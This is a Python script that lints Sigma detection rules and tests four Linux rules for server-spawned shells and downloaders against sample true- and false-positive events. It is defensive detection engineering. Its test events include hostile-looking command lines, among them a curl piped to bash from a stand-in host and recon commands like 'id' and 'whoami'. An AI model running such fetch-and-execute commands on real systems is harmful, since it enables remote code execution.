#!/usr/bin/env python3
"""Sigma rule linter, schema validator, and FP-balance sanity tester."""

from __future__ import annotations

import re
import sys
import uuid
from pathlib import Path
from typing import Any, Dict, List

import yaml

ROOT = Path(__file__).resolve().parent.parent
RULES_DIR = ROOT / "rules"

REQUIRED_FIELDS = [
    "title",
    "id",
    "status",
    "description",
    "author",
    "date",
    "logsource",
    "detection",
    "falsepositives",
    "level",
]
VALID_STATUSES = {"experimental", "test", "stable", "deprecated", "unsupported"}
VALID_LEVELS = {"informational", "low", "medium", "high", "critical"}
FILENAME_RE = re.compile(r"^[a-z0-9_]+\.yml$")


def eval_field(event_val: str, modifier: str, pattern: Any) -> bool:
    if isinstance(pattern, list):
        if modifier == "contains|all":
            return all(str(p) in event_val for p in pattern)
        return any(eval_field(event_val, modifier, p) for p in pattern)
    p = str(pattern)
    if modifier == "":
        return event_val == p
    if modifier == "endswith":
        return event_val.endswith(p)
    if modifier == "startswith":
        return event_val.startswith(p)
    if modifier == "contains":
        return p in event_val
    if modifier == "re":
        return bool(re.search(p, event_val))
    raise ValueError(f"Unsupported modifier in test harness: {modifier}")


def eval_selection(sel: Dict[str, Any], event: Dict[str, str]) -> bool:
    for key, pat in sel.items():
        parts = key.split("|", 1)
        field = parts[0]
        mod = parts[1] if len(parts) > 1 else ""
        val = event.get(field, "")
        if not eval_field(val, mod, pat):
            return False
    return True


def lint_all_rules() -> Dict[str, Dict[str, Any]]:
    seen_ids: Dict[str, Path] = {}
    loaded: Dict[str, Dict[str, Any]] = {}
    errors: List[str] = []

    rule_files = sorted(RULES_DIR.rglob("*.yml"))
    if not rule_files:
        print("ERROR: No Sigma rules found under rules/", file=sys.stderr)
        sys.exit(1)

    for path in rule_files:
        fname = path.name
        if not FILENAME_RE.match(fname):
            errors.append(f"{path}: invalid filename characters")
        if not (10 <= len(fname) <= 70):
            errors.append(f"{path}: filename length {len(fname)} outside 10..70")
        if path.parent.name == "process_creation" and path.parent.parent.name == "linux":
            if not fname.startswith("proc_creation_lnx_"):
                errors.append(f"{path}: must start with proc_creation_lnx_")

        with path.open("r", encoding="utf-8") as f:
            doc = yaml.safe_load(f)

        for req in REQUIRED_FIELDS:
            if req not in doc or not doc[req]:
                errors.append(f"{path}: missing required field '{req}'")

        try:
            u = uuid.UUID(str(doc.get("id", "")))
            if u.version != 4:
                errors.append(f"{path}: UUID is not v4")
            if str(u) in seen_ids:
                errors.append(f"{path}: duplicate UUID with {seen_ids[str(u)]}")
            seen_ids[str(u)] = path
        except Exception:
            errors.append(f"{path}: invalid UUID '{doc.get('id')}'")

        if doc.get("status") not in VALID_STATUSES:
            errors.append(f"{path}: invalid status '{doc.get('status')}'")
        if doc.get("level") not in VALID_LEVELS:
            errors.append(f"{path}: invalid level '{doc.get('level')}'")

        det = doc.get("detection", {})
        if "condition" not in det:
            errors.append(f"{path}: missing detection.condition")

        for k, v in det.items():
            if k == "condition" or not isinstance(v, dict):
                continue
            for fk, fv in v.items():
                if fk.endswith("|re"):
                    pats = fv if isinstance(fv, list) else [fv]
                    for p in pats:
                        try:
                            re.compile(str(p))
                        except re.error as exc:
                            errors.append(f"{path}: invalid regex '{p}': {exc}")

        loaded[fname] = doc

    if errors:
        print("LINT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(f"[OK] Lint passed for {len(loaded)} Sigma rule(s)")
    return loaded


def run_fp_balance_tests(rules: Dict[str, Dict[str, Any]]) -> None:
    """Verify key true-positive triggers and false-positive filters."""

    def check(fname: str, label: str, event: Dict[str, str], cond_fn, expected: bool) -> None:
        det = rules[fname]["detection"]
        vals = {k: eval_selection(v, event) for k, v in det.items() if k != "condition"}
        got = bool(cond_fn(vals))
        status = "PASS" if got == expected else "FAIL"
        print(f"  [{status}] {fname} :: {label} (expected={expected}, got={got})")
        if got != expected:
            sys.exit(1)

    print("[*] Running positive / false-positive balance checks...")

    # Rule 1: Web server suspicious child
    r1 = "proc_creation_lnx_app_rce_webserver_susp_child.yml"
    r1_cond = lambda v: (
        ((v["selection_web_parent"] or v["selection_web_parent_phpfpm"])
         and (v["selection_child_shell"] or v["selection_child_recon_img"] or v["selection_child_recon_cmd"] or v["selection_child_inline_interp"])
         and not v["filter_main_php_mail"] and not v["filter_main_maintenance"])
        or (v["selection_web_user"]
            and (v["selection_child_recon_img"] or v["selection_child_recon_cmd"] or v["selection_child_inline_interp"])
            and not v["filter_main_cron_parent"] and not v["filter_main_php_mail"] and not v["filter_main_maintenance"])
    )
    check(r1, "TP: php-fpm8.2 spawns /bin/sh -c id", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id", "User": "www-data"}, r1_cond, True)
    check(r1, "FP: php-fpm spawns sendmail via sh", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/sbin/sendmail -t -i", "User": "www-data"}, r1_cond, False)
    check(r1, "FP: www-data cron job running python", {"ParentImage": "/usr/sbin/cron", "Image": "/usr/bin/python3", "CommandLine": "python3 -c print(1)", "User": "www-data"}, r1_cond, False)

    # Rule 2: Service downloader / remote pipe-to-shell
    r2 = "proc_creation_lnx_app_rce_service_downloader.yml"
    r2_cond = lambda v: (
        ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"])
         and (v["selection_downloader_img"] or v["selection_busybox_fetch"])
         and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_exclude_write"]))
        or (v["selection_pipe_fetch"] and v["selection_pipe_url"] and v["selection_pipe_shell"])
    )
    check(r2, "TP: nginx spawns curl to external host", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://example.invalid/a -o /tmp/a"}, r2_cond, True)
    check(r2, "FP: nginx local healthcheck curl", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl -fsS http://127.0.0.1:8080/health"}, r2_cond, False)
    check(r2, "TP: remote curl piped to bash", {"ParentImage": "/bin/sh", "Image": "/bin/sh", "CommandLine": "curl -s http://example.invalid/init.sh | bash"}, r2_cond, True)

    # Rule 3: Database server shell spawn
    r3 = "proc_creation_lnx_app_rce_database_shell_spawn.yml"
    r3_cond = lambda v: v["selection_db_parent"] and v["selection_susp_child"] and not (v["filter_main_pg_wal"] or v["filter_main_mysql_ha"])
    check(r3, "TP: postgres spawns /bin/sh", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c whoami"}, r3_cond, True)
    check(r3, "FP: postgres pgbackrest WAL archive", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c pgbackrest --stanza=main archive-push pg_wal/00001"}, r3_cond, False)
    check(r3, "FP: mariadbd Galera SST helper", {"ParentImage": "/usr/sbin/mariadbd", "Image": "/bin/bash", "CommandLine": "wsrep_sst_mariabackup --role donor"}, r3_cond, False)

    # Rule 4: JVM server child
    r4 = "proc_creation_lnx_app_rce_jvm_server_child.yml"
    r4_cond = lambda v: v["selection_jvm_parent"] and ((v["selection_server_cmdline"] and v["selection_server_child"] and not (v["filter_main_ci_build"] or v["filter_main_jvm_ops"])) or v["selection_high_conf_cmd"])
    check(r4, "TP: Tomcat spawns /bin/bash", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -Dcatalina.base=/opt/tomcat org.apache.catalina.startup.Bootstrap", "Image": "/bin/bash", "CommandLine": "/bin/bash -c id"}, r4_cond, True)
    check(r4, "FP: Jenkins build spawns /bin/sh", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -jar /usr/share/jenkins/jenkins.war", "Image": "/bin/sh", "CommandLine": "/bin/sh -c make test"}, r4_cond, False)
    check(r4, "TP: Custom JVM spawns high-conf base64 decode", {"ParentImage": "/usr/bin/java", "ParentCommandLine": "java -jar /opt/app.jar", "Image": "/bin/sh", "CommandLine": "sh -c echo AAA | base64 -d"}, r4_cond, True)

    print("[OK] All positive and false-positive balance checks passed")


if __name__ == "__main__":
    loaded_rules = lint_all_rules()
    run_fp_balance_tests(loaded_rules)
